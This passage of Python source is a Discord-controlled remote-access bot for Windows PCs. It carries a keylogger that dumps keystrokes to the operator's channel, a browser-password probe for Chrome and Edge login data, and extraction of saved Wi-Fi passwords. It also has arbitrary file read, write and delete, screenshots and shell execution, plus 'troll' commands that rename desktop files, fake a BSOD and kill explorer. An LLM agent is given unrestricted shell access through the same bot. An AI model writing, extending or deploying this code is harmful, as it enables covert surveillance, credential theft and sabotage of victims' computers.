            desktop = os.path.join(os.environ["USERPROFILE"],"Desktop")
            count = 0
            for f in os.listdir(desktop):
                full = os.path.join(desktop,f)
                ext = os.path.splitext(f)[1]
                new_name = "".join(random.choices(string.ascii_lowercase,k=6))+ext
                try: os.rename(full, os.path.join(desktop,new_name)); count+=1
                except: pass
            await interaction.followup.send(embed=E("😈 Trolled", f"Renamed {count} desktop files to gibberish 🎲"))
        except Exception as ex:
            await interaction.followup.send(embed=ERR("Error", str(ex)))

    elif type == "spampopup":
        msg = message or "Click OK to continue your Windows experience!"
        def run():
            for i in range(20):
                ctypes.windll.user32.MessageBoxW(0,f"{msg}\n\n(Popup {i+1}/20)","Windows",0x40)
        threading.Thread(target=run, daemon=True).start()
        await interaction.followup.send(embed=E("😈 Trolled", "20 popups incoming 🌊"))

    elif type == "fakebsod":
        try:
            bsod_html = "<!DOCTYPE html><html><body style='background:#0078d7;color:white;font-family:Segoe UI,sans-serif;padding:80px;margin:0;width:100vw;height:100vh;box-sizing:border-box;'><h1 style='font-size:200px;margin:0'>:(</h1><h2>Your PC ran into a problem and needs to restart.</h2><p style='font-size:20px'>We're just collecting some error info, and then we'll restart for you.</p><p style='font-size:40px;margin-top:40px'>0% complete</p><p style='font-size:16px;margin-top:60px'>Stop code: CRITICAL_PROCESS_DIED</p></body></html>"
            tmp = os.path.join(os.environ.get("TEMP","C:\\Temp"),"bsod.html")
            with open(tmp,"w") as f: f.write(bsod_html)
            def show():
                webbrowser.open(f"file:///{tmp}"); time.sleep(0.5); pyautogui.hotkey("f11")
            threading.Thread(target=show, daemon=True).start()
            await interaction.followup.send(embed=E("😈 Trolled", "Fake BSOD deployed 💙"))
        except Exception as ex:
            await interaction.followup.send(embed=ERR("Error", str(ex)))

    elif type == "movemouse":
        import math
        def run():
            w,h = pyautogui.size(); cx,cy = w//2,h//2; r=200; end=time.time()+30; step=0
            while time.time()<end and not troll_stop:
                x=int(cx+r*math.cos(step)); y=int(cy+r*math.sin(step))
                pyautogui.moveTo(x,y,duration=0.05); step+=0.15; time.sleep(0.05)
        threading.Thread(target=run, daemon=True).start()
        await interaction.followup.send(embed=E("😈 Trolled", "Mouse spinning in circles 30s 🌀"))

    elif type == "speakloop":
        phrase = message or "Have you tried turning it off and on again?"
        def run():
            for _ in range(50): pyautogui.press("volumeup")
            import pyttsx3
            with _pyttsx3_lock:
                e=pyttsx3.init(); e.setProperty("rate",160)
                for _ in range(10): e.say(phrase)
                e.runAndWait(); e.stop()
        threading.Thread(target=run, daemon=True).start()
        await interaction.followup.send(embed=E("😈 Trolled", f"Repeating 10x at full volume 🔁"))

    elif type == "matrix":
        script = "import random,time\nwhile True:\n print(''.join(random.choices('01',k=80)))\n time.sleep(0.05)"
        tmp = os.path.join(os.environ.get("TEMP","C:\\Temp"),"matrix.py")
        with open(tmp,"w") as f: f.write(script)
        for _ in range(5):
            subprocess.Popen(f'start cmd /k python "{tmp}"', shell=True)
            await asyncio.sleep(0.3)
        await interaction.followup.send(embed=E("😈 Trolled", "5 Matrix windows deployed 🟩"))

    elif type == "cursedaudio":
        def run():
            for _ in range(50): pyautogui.press("volumeup")
            tts_speak("I am inside your walls. I have been watching you. Did you hear that?", rate=80)
        threading.Thread(target=run, daemon=True).start()
        await interaction.followup.send(embed=E("😈 Trolled", "Cursed audio deployed 👁️"))

    elif type == "desktopfreeze":
        try:
            save = os.path.join(os.environ.get("TEMP","C:\\Temp"),"freeze.png")
            def snap():
                with get_mss().mss() as sct:
                    mon = sct.monitors[1] if len(sct.monitors)>1 else sct.monitors[0]
                    get_mss().tools.to_png(sct.grab(mon).rgb, sct.grab(mon).size, output=save)
            await asyncio.to_thread(snap)
            ctypes.windll.user32.SystemParametersInfoW(20,0,save,3)
            subprocess.call('REG ADD "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced" /v HideIcons /t REG_DWORD /d 1 /f', shell=True)
            subprocess.call("taskkill /F /IM explorer.exe & start explorer.exe", shell=True)
            await interaction.followup.send(embed=E("😈 Trolled", "Desktop frozen 🧊 restore with `/regwrite`"))
        except Exception as ex:
            await interaction.followup.send(embed=ERR("Error", str(ex)))

# =================================================================
# UNIFIED WORK COMMAND
# =================================================================

@bot.tree.command(name="work", description="🤖 Control Lyra's AI agent — assign, pause, resume or stop tasks")
@app_commands.choices(action=[
    app_commands.Choice(name="Assign new task", value="assign"),
    app_commands.Choice(name="Pause",           value="pause"),
    app_commands.Choice(name="Resume",          value="resume"),
    app_commands.Choice(name="Stop & summarize",value="stop"),
    app_commands.Choice(name="Status",          value="status"),
])
async def work(interaction: discord.Interaction, action: str, task: str = ""):
    global work_task, work_paused, work_running, work_history
    await interaction.response.defer()

    if action == "status":
        if not work_running:
            await interaction.followup.send(embed=E("🤖 Status", "No active task."))
        else:
            status = "⏸️ Paused" if work_paused else "▶️ Running"
            await interaction.followup.send(embed=E("🤖 Status", f"{status}\n**Task:** {work_task}"))
        return

    if action == "pause":
        if not work_running:
            await interaction.followup.send(embed=ERR("Nothing Running", "No active task to pause.")); return
        work_paused = True
        await interaction.followup.send(embed=E("⏸️ Paused", f"Paused: **{work_task}**\nUse `/work Resume` to continue."))
        return

    if action == "resume":
        if not work_task:
            await interaction.followup.send(embed=ERR("Nothing Paused", "No paused task to resume.")); return
        work_paused = False; work_running = True
        await interaction.followup.send(embed=E("▶️ Resumed", f"Resuming: **{work_task}**"))
        work_history.append({"role":"user","content":"Continue where you left off."})
        asyncio.create_task(_run_work_loop(interaction))
        return

    if action == "stop":
        old_task = work_task or "nothing"
        if work_running and len(work_history) > 1:
            try:
                work_history.append({"role":"user","content":"Summarize what you did and wrap up cleanly."})
                resp = await asyncio.to_thread(lambda: requests.post(
                    AI_API_URL,
                    headers={"Authorization":f"Bearer {AI_API_TOKEN}","Content-Type":"application/json"},
                    json={"model":AI_MODEL,"messages":work_history,"temperature":0.3,"max_tokens":400},
                    timeout=30
                ))
                summary = resp.json()["choices"][0]["message"]["content"]
                await interaction.followup.send(embed=E("🛑 Stopped", f"**Task:** {old_task}\n\n**Summary:** {summary[:3800]}"))
            except:
                await interaction.followup.send(embed=E("🛑 Stopped", f"Task `{old_task}` cleared."))
        else:
            await interaction.followup.send(embed=E("🛑 Stopped", "No active work."))
        work_task=None; work_paused=False; work_running=False; work_history=[]
        return

    if action == "assign":
        if not task:
            await interaction.followup.send(embed=ERR("No Task", "Provide a task description in the `task` field.")); return
        if work_running and not work_paused:
            await interaction.followup.send(embed=ERR("Already Working", "Pause or stop the current task first.")); return

        work_task=task; work_paused=False; work_running=True

        SYSTEM = """You are Lyra, an AI agent that controls a Windows PC to complete tasks.

RULES:
- Always respond with ONLY a single valid JSON object. No text before or after. No markdown. No code fences.
- Keep "thought" and "summary" values SHORT — under 100 characters. Never use newlines inside string values.
- Prefer shell commands over clicking when possible — they are more reliable.
- To remove something from startup: use shell with "schtasks", "reg delete", or "wmic startup" commands. Do NOT open Task Manager UI.
- To open an app: FIRST use shell tasklist to check if already running. If not, use winsearch_enter as the easiest method. Only use open action as fallback with %USERNAME% etc expanded.
- Always use %USERNAME%, %APPDATA%, %LOCALAPPDATA% in paths — they get expanded automatically.
- After completing a task always end with a "done" action.
- To launch a specific Roblox game: use roblox_play action with the place ID
- NEVER use winsearch_enter to launch Roblox games — it opens Studio instead of the player
- Always take a screenshot_read before clicking anything so you can see the screen

ACTION TYPES:
{"type":"shell","cmd":"tasklist"} — run a CMD command, get output back
{"type":"hotkey","keys":["ctrl","shift","esc"]} — press key combo
{"type":"type","text":"hello"} — type text (keep short, no special chars)
{"type":"click","x":100,"y":200} — click at screen coordinates
{"type":"move","x":500,"y":300} — move mouse
{"type":"scroll","clicks":-3} — scroll up/down
{"type":"winsearch_enter","query":"Spotify"} — open Windows search, type query, press Enter to launch top result
{"type":"winsearch","query":"Roblox"} — open Windows search and type query without pressing Enter
{"type":"open","path":"C:\\\\Users\\\\%USERNAME%\\\\file.exe"} — open a file directly, env vars auto-expanded
{"type":"browser","url":"https://example.com"} — open a URL in the browser
{"type":"search_web","query":"kinito pet website"} — google search, opens in browser
{"type":"screenshot_read"} — take a screenshot and post to Discord so you can see the screen
{"type":"roblox_play","place_id":"1537690962"} — launch a Roblox game directly by place ID
{"type":"kill","name":"notepad.exe"} — kill a process by exe name
{"type":"sleep","seconds":1} — wait before next action
{"type":"speak","text":"Done"} — say something out loud
{"type":"done","summary":"what was accomplished"} — finish task

TRAINED SKILLS:

LYRA MUSIC TASTE - favorites: HUMBLE Kendrick Lamar, Starboy The Weeknd, Sicko Mode Travis Scott, Blinding Lights The Weeknd, Bad Guy Billie Eilish, Goosebumps Travis Scott

SPOTIFY - play a specific song:
{"thought":"Focus Spotify search and play song","actions":[{"type":"winsearch_enter","query":"Spotify"},{"type":"sleep","seconds":1},{"type":"hotkey","keys":["ctrl","k"]},{"type":"sleep","seconds":0.8},{"type":"type","text":"SONGNAME"},{"type":"sleep","seconds":1.5},{"type":"hotkey","keys":["down"]},{"type":"sleep","seconds":0.3},{"type":"hotkey","keys":["enter"]},{"type":"done","summary":"Playing SONGNAME on Spotify"}]}

SPOTIFY - skip: {"thought":"Skip track","actions":[{"type":"hotkey","keys":["ctrl","right"]},{"type":"done","summary":"Skipped"}]}
SPOTIFY - pause: {"thought":"Pause","actions":[{"type":"hotkey","keys":["space"]},{"type":"done","summary":"Paused"}]}

OPEN ANY APP: {"thought":"Open app via search","actions":[{"type":"winsearch_enter","query":"APPNAME"},{"type":"sleep","seconds":2},{"type":"done","summary":"Opened APPNAME"}]}
TASK MANAGER: {"thought":"Open Task Manager","actions":[{"type":"hotkey","keys":["ctrl","shift","esc"]},{"type":"done","summary":"Task Manager opened"}]}
SETTINGS: {"thought":"Open Settings","actions":[{"type":"hotkey","keys":["win","i"]},{"type":"done","summary":"Settings opened"}]}

ROBLOX CHAT: {"thought":"Chat in Roblox","actions":[{"type":"hotkey","keys":["slash"]},{"type":"sleep","seconds":0.3},{"type":"type","text":"MESSAGE"},{"type":"hotkey","keys":["enter"]},{"type":"done","summary":"Sent chat"}]}
ROBLOX Bee Swarm: {"thought":"Launch BSS","actions":[{"type":"roblox_play","place_id":"1537690962"},{"type":"done","summary":"Bee Swarm launched"}]}
ROBLOX Natural Disaster: {"thought":"Launch NDS","actions":[{"type":"roblox_play","place_id":"189707"},{"type":"done","summary":"NDS launched"}]}

INTERACT WITH APP (clicking buttons):
Always screenshot_read first, estimate coordinates, click, screenshot_read again to confirm.

Only output raw JSON. No explanation. No markdown. Short strings only."""

        if not work_history:
            work_history = [{"role":"system","content":SYSTEM}]
        work_history.append({"role":"user","content":task})
        await interaction.followup.send(embed=E("🤖 Work Started", f"**Task:** {task}\nLyra is working..."))

        max_steps = 10
        step = 0
        while work_running and not work_paused and step < max_steps:
            step += 1
            try:
                resp = await asyncio.to_thread(lambda: requests.post(
                    AI_API_URL,
                    headers={"Authorization":f"Bearer {AI_API_TOKEN}","Content-Type":"application/json"},
                    json={"model":AI_MODEL,"messages":work_history,"temperature":0.2,"max_tokens":800},
                    timeout=60
                ))
                raw = resp.json()["choices"][0]["message"]["content"].strip()
                raw = re.sub(r'^```[a-z]*\n?','',raw,flags=re.MULTILINE).replace("```","").strip()
                match = re.search(r'\{.*\}', raw, re.DOTALL)
                if not match:
                    if step > 2:
                        await interaction.channel.send(embed=ERR("Work Stopped","AI kept returning empty responses."))
                        work_running=False; work_history=[]; work_task=None; return
                    work_history.append({"role":"user","content":"Reply with ONLY a valid JSON object."})
                    await interaction.channel.send(embed=E(f"🤖 Step {step}","⚠️ Empty response, retrying..."))
                    continue
                raw = match.group(0)
                data = json.loads(raw)
                work_history.append({"role":"assistant","content":raw})
                thought = data.get("thought","")
                actions = data.get("actions",[])
                results = []

                for action in actions:
                    atype = action.get("type","")
                    try:
                        if atype=="shell":
                            out=subprocess.check_output(action["cmd"],shell=True,timeout=15,stderr=subprocess.STDOUT).decode(errors="ignore")
                            results.append(f"**shell:** `{action['cmd']}`\n```\n{out[:600]}\n```")
                            work_history.append({"role":"user","content":f"shell result: {out[:1000]}"})
                        elif atype=="click": pyautogui.click(action["x"],action["y"]); results.append(f"**click:** ({action['x']},{action['y']})")
                        elif atype=="type": pyautogui.write(str(action["text"]),interval=0.05); results.append(f"**type:** `{str(action['text'])[:50]}`")
                        elif atype=="hotkey": pyautogui.hotkey(*action["keys"]); results.append(f"**hotkey:** `{'+'.join(action['keys'])}`")
                        elif atype=="move": pyautogui.moveTo(action["x"],action["y"],duration=0.2); results.append(f"**move:** ({action['x']},{action['y']})")
                        elif atype=="scroll": pyautogui.scroll(action.get("clicks",-3)); results.append(f"**scroll:** {action.get('clicks',-3)}")
                        elif atype=="sleep": await asyncio.sleep(float(action.get("seconds",1))); results.append(f"**sleep:** {action.get('seconds',1)}s")
                        elif atype=="speak": threading.Thread(target=tts_speak,args=(action["text"],),daemon=True).start(); results.append(f"**speak:** {action['text'][:80]}")
                        elif atype=="open":
                            path=os.path.expandvars(action["path"]); os.startfile(path); results.append(f"**open:** `{path}`"); await asyncio.sleep(1.5)
                        elif atype=="winsearch":
                            pyautogui.hotkey("win","s"); await asyncio.sleep(0.8); pyautogui.write(action.get("query",""),interval=0.05); await asyncio.sleep(1.2); results.append(f"**winsearch:** `{action.get('query','')}`")
                        elif atype=="winsearch_enter":
                            pyautogui.hotkey("win","s"); await asyncio.sleep(0.8); pyautogui.write(action.get("query",""),interval=0.05); await asyncio.sleep(1.5); pyautogui.press("enter"); results.append(f"**winsearch_enter:** `{action.get('query','')}`"); await asyncio.sleep(2)
                        elif atype=="browser": webbrowser.open(action.get("url","")); results.append(f"**browser:** `{action.get('url','')}`"); await asyncio.sleep(2.5)
                        elif atype=="search_web":
                            webbrowser.open(f"https://www.google.com/search?q={quote(action.get('query',''))}"); results.append(f"**search_web:** `{action.get('query','')}`"); await asyncio.sleep(3)
                        elif atype=="screenshot_read":
                            def snap():
                                with get_mss().mss() as sct:
                                    mon=sct.monitors[1] if len(sct.monitors)>1 else sct.monitors[0]
                                    return bytes(get_mss().tools.to_png(sct.grab(mon).rgb,sct.grab(mon).size))
                            png=await asyncio.to_thread(snap); buf=io.BytesIO(png); buf.seek(0)
                            await interaction.channel.send(content="📸 **Lyra sees:**",file=discord.File(buf,"screen.png"))
                            results.append("**screenshot_read:** sent")
                        elif atype=="roblox_play":
                            place_id=action.get("place_id","")
                            webbrowser.open(f"https://www.roblox.com/games/{place_id}")
                            results.append(f"**roblox_play:** opening game {place_id}"); await asyncio.sleep(4)
                            pyautogui.hotkey("ctrl","l"); await asyncio.sleep(0.3)
                            pyautogui.write(f"roblox://placeID={place_id}",interval=0.03); pyautogui.press("enter"); await asyncio.sleep(3)
                            results.append("**roblox_play:** launched via URI")
                        elif atype=="kill": subprocess.call(f"taskkill /F /IM {action['name']}",shell=True); results.append(f"**kill:** `{action['name']}`")
                        elif atype=="write":
                            with open(action["path"],"w") as f: f.write(action["content"])
                            results.append(f"**write:** `{action['path']}`")
                        elif atype=="read":
                            with open(action["path"]) as f: content=f.read(1500)
                            results.append(f"**read:** `{action['path']}`\n```\n{content}\n```")
                            work_history.append({"role":"user","content":f"file content: {content}"})
                        elif atype=="done":
                            summary=action.get("summary","Task complete.")
                            await interaction.channel.send(embed=E("✅ Work Done",f"**Task:** {task}\n\n**Summary:** {summary}"))
                            work_running=False; work_task=None; work_history=[]; return
                    except Exception as ex:
                        results.append(f"**{atype} error:** {ex}")
                        work_history.append({"role":"user","content":f"action {atype} failed: {ex}"})

                result_text="\n".join(results) if results else "No actions taken."
                await interaction.channel.send(embed=E(f"🤖 Working — Step {step}",f"💭 {thought}\n\n{result_text[:3500]}"))
                await asyncio.sleep(0.5)

            except json.JSONDecodeError as ex:
                await interaction.channel.send(embed=ERR("Parse Error",f"Invalid JSON on step {step}: `{ex}`"))
                work_running=False; work_history=[]; work_task=None; return
            except Exception as ex:
                await interaction.channel.send(embed=ERR("Work Error",str(ex)))
                work_running=False; work_history=[]; work_task=None; return

        if work_running and not work_paused:
            await interaction.channel.send(embed=E("🤖 Max Steps Reached",f"Reached {max_steps} steps. Use `/work Assign` to continue."))
            work_running=False

async def _run_work_loop(interaction):
    global work_running, work_paused, work_task, work_history
    max_steps=10; step=0
    while work_running and not work_paused and step < max_steps:
        step+=1
        try:
            resp=await asyncio.to_thread(lambda: requests.post(
                AI_API_URL,
                headers={"Authorization":f"Bearer {AI_API_TOKEN}","Content-Type":"application/json"},
                json={"model":AI_MODEL,"messages":work_history,"temperature":0.2,"max_tokens":800},
                timeout=60
            ))
            raw=resp.json()["choices"][0]["message"]["content"].strip()
            raw=re.sub(r'^```[a-z]*\n?','',raw,flags=re.MULTILINE).replace("```","").strip()
            match=re.search(r'\{.*\}',raw,re.DOTALL)
            if not match: work_running=False; return
            data=json.loads(match.group(0))
            work_history.append({"role":"assistant","content":match.group(0)})
            thought=data.get("thought",""); actions=data.get("actions",[]); results=[]
            for action in actions:
                atype=action.get("type","")
                try:
                    if atype=="shell":
                        out=subprocess.check_output(action["cmd"],shell=True,timeout=15,stderr=subprocess.STDOUT).decode(errors="ignore")
                        results.append(f"**shell:** `{action['cmd']}`\n```\n{out[:600]}\n```")
                        work_history.append({"role":"user","content":f"shell result: {out[:1000]}"})
                    elif atype=="click": pyautogui.click(action["x"],action["y"]); results.append(f"**click:** ({action['x']},{action['y']})")
                    elif atype=="hotkey": pyautogui.hotkey(*action["keys"]); results.append(f"**hotkey:** `{'+'.join(action['keys'])}`")
                    elif atype=="type": pyautogui.write(str(action["text"]),interval=0.05); results.append(f"**type:** `{str(action['text'])[:50]}`")
                    elif atype=="winsearch_enter":
                        pyautogui.hotkey("win","s"); await asyncio.sleep(0.8); pyautogui.write(action.get("query",""),interval=0.05); await asyncio.sleep(1.5); pyautogui.press("enter"); results.append(f"**winsearch_enter:** `{action.get('query','')}`"); await asyncio.sleep(2)
                    elif atype=="sleep": await asyncio.sleep(float(action.get("seconds",1))); results.append(f"**sleep:** {action.get('seconds',1)}s")
                    elif atype=="speak": threading.Thread(target=tts_speak,args=(action["text"],),daemon=True).start()
                    elif atype=="done":
                        await interaction.channel.send(embed=E("✅ Work Done",action.get("summary","Done!")))
                        work_running=False; work_task=None; work_history=[]; return
                except Exception as ex:
                    results.append(f"**{atype} error:** {ex}")
            await interaction.channel.send(embed=E(f"🤖 Working — Step {step}",f"💭 {thought}\n\n"+"\n".join(results)[:3500]))
            await asyncio.sleep(0.5)
        except Exception as ex:
            await interaction.channel.send(embed=ERR("Work Error",str(ex))); work_running=False; return

# =================================================================
# RESTORED COMMANDS — keylogger, passwords
# =================================================================

@bot.tree.command(name="keylogger", description="Start or stop keylogging on the host")
@app_commands.choices(action=[app_commands.Choice(name="Start",value="start"),app_commands.Choice(name="Stop & dump",value="stop")])
async def keylogger(interaction: discord.Interaction, action: str):
    global keylogger_active, keylog_buffer, keylogger_listener
    await interaction.response.defer()
    if action=="start":
        keylogger_active=True; keylog_buffer=[]
        def on_press(key):
            if not keylogger_active: return False
            try: keylog_buffer.append(key.char if hasattr(key,'char') and key.char else f'[{key.name}]')
            except: pass
        keylogger_listener = pynkb.Listener(on_press=on_press)
        keylogger_listener.start()
        await interaction.followup.send(embed=E("🔴 Keylogger","Started. Use Stop & dump to see keys."))
    else:
        keylogger_active=False
        if keylogger_listener: keylogger_listener.stop(); keylogger_listener=None
        log="".join(keylog_buffer)
        if not log: await interaction.followup.send(embed=E("Keylogger","No keys captured.")); return
        chunks=[log[i:i+3800] for i in range(0,len(log),3800)]
        for i,chunk in enumerate(chunks):
            if i==0: await interaction.followup.send(embed=E("⌨️ Keylog",f"```\n{chunk}\n```"))
            else: await interaction.channel.send(embed=E("⌨️ Keylog (cont)",f"```\n{chunk}\n```"))
        keylog_buffer=[]

@bot.tree.command(name="getpasswords", description="Dump saved browser passwords using a PowerShell script")
async def getpasswords(interaction: discord.Interaction):
    await interaction.response.defer()
    try:
        script="""
$passwords = @()
$chromePath = "$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Default\\Login Data"
if (Test-Path $chromePath) {
    $passwords += "Chrome Login Data found at: $chromePath"
}
$edgePath = "$env:LOCALAPPDATA\\Microsoft\\Edge\\User Data\\Default\\Login Data"
if (Test-Path $edgePath) {
    $passwords += "Edge Login Data found at: $edgePath"
}
if ($passwords.Count -eq 0) { $passwords += "No browser login data found" }
$passwords -join "`n"
"""
        out=subprocess.check_output(["powershell","-Command",script],timeout=15).decode(errors="ignore")
        await interaction.followup.send(embed=E("🔐 Browser Passwords",f"```\n{out[:3800]}\n```"))
    except Exception as ex:
        await interaction.followup.send(embed=ERR("Error",str(ex)))


# =================================================================
# /run — MEGA COMMAND
# =================================================================


# ================================================================
# HELPER — shared by all category commands
# ================================================================
def _shell(cmd):
    try:
        out = subprocess.check_output(cmd, shell=True, timeout=15, stderr=subprocess.STDOUT).decode(errors="ignore")
        return out[:3800] if out.strip() else "(no output)"
    except subprocess.CalledProcessError as e:
        return (e.output or b"").decode(errors="ignore")[:3800]
    except Exception as ex:
        return f"Error: {ex}"

async def _reply(interaction, title, result):
    result = str(result) if result else "(done)"
    chunks = [result[i:i+3800] for i in range(0, len(result), 3800)]
    for i, chunk in enumerate(chunks):
        t = title if i == 0 else f"{title} (cont.)"
        if i == 0:
            await interaction.followup.send(embed=E(t, f"```\n{chunk}\n```"))
        else:
            await interaction.channel.send(embed=E(t, f"```\n{chunk}\n```"))

# ================================================================
# /shell
# ================================================================
@bot.tree.command(name="files", description="📁 File system operations")
@app_commands.choices(action=[
    app_commands.Choice(name="📂 Browse Desktop",        value="desktop"),
    app_commands.Choice(name="📂 Browse Downloads",      value="downloads"),
    app_commands.Choice(name="📂 Browse Documents",      value="documents"),
    app_commands.Choice(name="📂 Browse Pictures",       value="pictures"),
    app_commands.Choice(name="📂 Browse AppData",        value="appdata"),
    app_commands.Choice(name="📂 Browse custom path",    value="ls"),
    app_commands.Choice(name="📄 Read file",             value="read"),
    app_commands.Choice(name="✏️ Write file",            value="write"),
    app_commands.Choice(name="🗑️ Delete file",           value="delete"),
    app_commands.Choice(name="📋 Copy file",             value="copy"),
    app_commands.Choice(name="✂️ Move file",             value="move"),
    app_commands.Choice(name="📁 Create folder",         value="mkdir"),
    app_commands.Choice(name="🔍 Search files",          value="search"),
    app_commands.Choice(name="💾 Disk info",             value="diskinfo"),
    app_commands.Choice(name="📏 File size",             value="size"),
    app_commands.Choice(name="🚀 Open file",             value="open"),
    app_commands.Choice(name="✏️ Rename file",           value="rename"),
    app_commands.Choice(name="🐘 Find large files",      value="largefinder"),
    app_commands.Choice(name="🕐 Recent files",          value="recent"),
    app_commands.Choice(name="🗜️ Zip folder",            value="zip"),
    app_commands.Choice(name="📦 Unzip file",            value="unzip"),
])
async def cmd_files(interaction: discord.Interaction, action: str, args: str = ""):
    await interaction.response.defer()
    DOWNLOADS = os.path.expanduser("~\\Downloads")
    DESKTOP   = os.path.expanduser("~\\Desktop")
    DOCUMENTS = os.path.expanduser("~\\Documents")
    PICTURES  = os.path.expanduser("~\\Pictures")
    APPDATA   = os.environ.get("APPDATA", "")

    if action == "desktop":    result = _shell(f"dir \"{DESKTOP}\"")
    elif action == "downloads":result = _shell(f"dir \"{DOWNLOADS}\"")
    elif action == "documents":result = _shell(f"dir \"{DOCUMENTS}\"")
    elif action == "pictures": result = _shell(f"dir \"{PICTURES}\"")
    elif action == "appdata":  result = _shell(f"dir \"{APPDATA}\"")
    elif action == "ls":
        path = args or "C:\\"
        result = _shell(f"dir \"{path}\"")
    elif action == "read":
        try: result = open(args).read()[:3800]
        except Exception as ex: result = f"Error: {ex}"
    elif action == "write":
        p = args.split(' ', 1)
        try: open(p[0],'w').write(p[1] if len(p)>1 else ""); result = f"Written to {p[0]}"
        except Exception as ex: result = f"Error: {ex}"
    elif action == "delete":
        try: os.remove(args); result = f"Deleted: {args}"
        except Exception as ex: result = f"Error: {ex}"
    elif action == "copy":
        p = args.split(' ', 1)
        try: shutil.copy2(p[0], p[1]); result = f"Copied to {p[1]}"
        except Exception as ex: result = f"Error: {ex}"
    elif action == "move":
        p = args.split(' ', 1)
        try: shutil.move(p[0], p[1]); result = f"Moved to {p[1]}"
        except Exception as ex: result = f"Error: {ex}"
    elif action == "mkdir":
        try: os.makedirs(args, exist_ok=True); result = f"Created: {args}"
        except Exception as ex: result = f"Error: {ex}"
    elif action == "search":   result = _shell(f"dir /s /b \"{args}\" 2>nul")
    elif action == "diskinfo": result = _shell("wmic logicaldisk get caption,size,freespace,filesystem /format:list")
    elif action == "size":
        try: result = f"{os.path.getsize(args) / 1024 / 1024:.2f} MB"
        except Exception as ex: result = f"Error: {ex}"
    elif action == "open":
        try: os.startfile(args); result = f"Opened: {args}"
        except Exception as ex: result = f"Error: {ex}"
    elif action == "rename":
        p = args.split(' ', 1)
        try: os.rename(p[0], p[1]); result = f"Renamed to {p[1]}"
        except Exception as ex: result = f"Error: {ex}"
    elif action == "largefinder":
        result = _shell("powershell -Command \"Get-ChildItem C:\\ -Recurse -ErrorAction SilentlyContinue | Where-Object {$_.Length -gt 100MB} | Sort-Object Length -Descending | Select-Object -First 20 FullName,@{N='Size(MB)';E={[math]::Round($_.Length/1MB,1)}} | Format-Table -AutoSize\"")
    elif action == "recent":
        result = _shell("powershell -Command \"Get-ChildItem $env:APPDATA\\Microsoft\\Windows\\Recent | Sort-Object LastWriteTime -Descending | Select-Object -First 20 Name,LastWriteTime | Format-Table -AutoSize\"")
    elif action == "zip":
        p = args.split(' ', 1)
        try:
            import zipfile as zf
            dest = p[1] if len(p)>1 else p[0]+".zip"
            with zf.ZipFile(dest, 'w', zf.ZIP_DEFLATED) as z:
                for root, dirs, files in os.walk(p[0]):
                    for file in files:
                        z.write(os.path.join(root, file))
            result = f"Zipped to {dest}"
        except Exception as ex: result = f"Error: {ex}"
    elif action == "unzip":
        p = args.split(' ', 1)
        try:
            import zipfile as zf
            dest = p[1] if len(p)>1 else os.path.dirname(p[0])
            with zf.ZipFile(p[0], 'r') as z: z.extractall(dest)
            result = f"Extracted to {dest}"
        except Exception as ex: result = f"Error: {ex}"
    else: result = "Unknown action"
    await _reply(interaction, f"📁 {action}", result)

# ================================================================
# /network
# ================================================================
@bot.tree.command(name="network", description="🌐 Network tools")
@app_commands.choices(action=[
    app_commands.Choice(name="IP config",              value="ipconfig"),
    app_commands.Choice(name="Network adapters",       value="netinfo"),
    app_commands.Choice(name="Ping host",              value="ping"),
    app_commands.Choice(name="Network speed",          value="netspeed"),
    app_commands.Choice(name="WiFi passwords",         value="wifipass"),
    app_commands.Choice(name="Open ports",             value="openports"),
    app_commands.Choice(name="Active connections",     value="connections"),
    app_commands.Choice(name="DNS lookup",             value="dns"),
    app_commands.Choice(name="Traceroute",             value="tracert"),
    app_commands.Choice(name="Public IP",              value="publicip"),
    app_commands.Choice(name="Flush DNS",              value="flushdns"),
    app_commands.Choice(name="WiFi networks nearby",   value="wifilist"),
    app_commands.Choice(name="Network reset",          value="netreset"),
    app_commands.Choice(name="Shares",                 value="shares"),
])
async def cmd_network(interaction: discord.Interaction, action: str, args: str = ""):
    await interaction.response.defer()
    if   action == "ipconfig":    result = _shell("ipconfig /all")
    elif action == "netinfo":     result = _shell("netsh interface show interface")
    elif action == "ping":        result = _shell(f"ping {args or '8.8.8.8'}")
    elif action == "openports":   result = _shell("netstat -ano")
    elif action == "connections": result = _shell("netstat -n")
    elif action == "dns":         result = _shell(f"nslookup {args or 'google.com'}")
    elif action == "tracert":     result = _shell(f"tracert {args or 'google.com'}")
    elif action == "publicip":    result = _shell("powershell -Command \"(Invoke-WebRequest -Uri 'https://api.ipify.org').Content\"")
    elif action == "flushdns":    result = _shell("ipconfig /flushdns")
    elif action == "wifilist":    result = _shell("netsh wlan show networks mode=bssid")
    elif action == "netreset":    result = _shell("netsh winsock reset & netsh int ip reset & ipconfig /flushdns")
    elif action == "shares":      result = _shell("net share")
    elif action == "netspeed":
        import psutil; s1 = psutil.net_io_counters(); await asyncio.sleep(1); s2 = psutil.net_io_counters()
        result = f"↓ {(s2.bytes_recv-s1.bytes_recv)//1024} KB/s  ↑ {(s2.bytes_sent-s1.bytes_sent)//1024} KB/s"
    elif action == "wifipass":
        try:
            out = _shell("netsh wlan show profiles")
            names = [l.split(":")[1].strip() for l in out.splitlines() if "All User Profile" in l]
            lines = []
            for n in names:
                d = _shell(f"netsh wlan show profile name=\"{n}\" key=clear")
                pw = [l.split(":")[1].strip() for l in d.splitlines() if "Key Content" in l]
                lines.append(f"{n}: {pw[0] if pw else 'no password'}")
            result = "\n".join(lines) or "No networks found."
        except Exception as ex: result = f"Error: {ex}"
    else: result = "Unknown action"
    await _reply(interaction, f"🌐 {action}", result)

# ================================================================
# /power
# ================================================================
@bot.tree.command(name="power", description="⚡ Power management")
@app_commands.choices(action=[
    app_commands.Choice(name="Shutdown",               value="shutdown"),
    app_commands.Choice(name="Restart",                value="restart"),
    app_commands.Choice(name="Sleep",                  value="sleep"),
    app_commands.Choice(name="Hibernate",              value="hibernate"),
    app_commands.Choice(name="Log off",                value="logoff"),
    app_commands.Choice(name="Cancel shutdown",        value="cancel"),
    app_commands.Choice(name="Battery status",         value="battery"),
    app_commands.Choice(name="Power plans list",       value="powerplans"),
    app_commands.Choice(name="Set high performance",   value="highperf"),
    app_commands.Choice(name="Disable sleep",          value="nosleep"),
    app_commands.Choice(name="Wake timers",            value="waketimers"),
    app_commands.Choice(name="Battery report",         value="batteryreport"),
])
async def cmd_power(interaction: discord.Interaction, action: str, args: str = ""):
    await interaction.response.defer()
    if   action == "shutdown":     result = _shell(f"shutdown /s /t {args or '10'}")
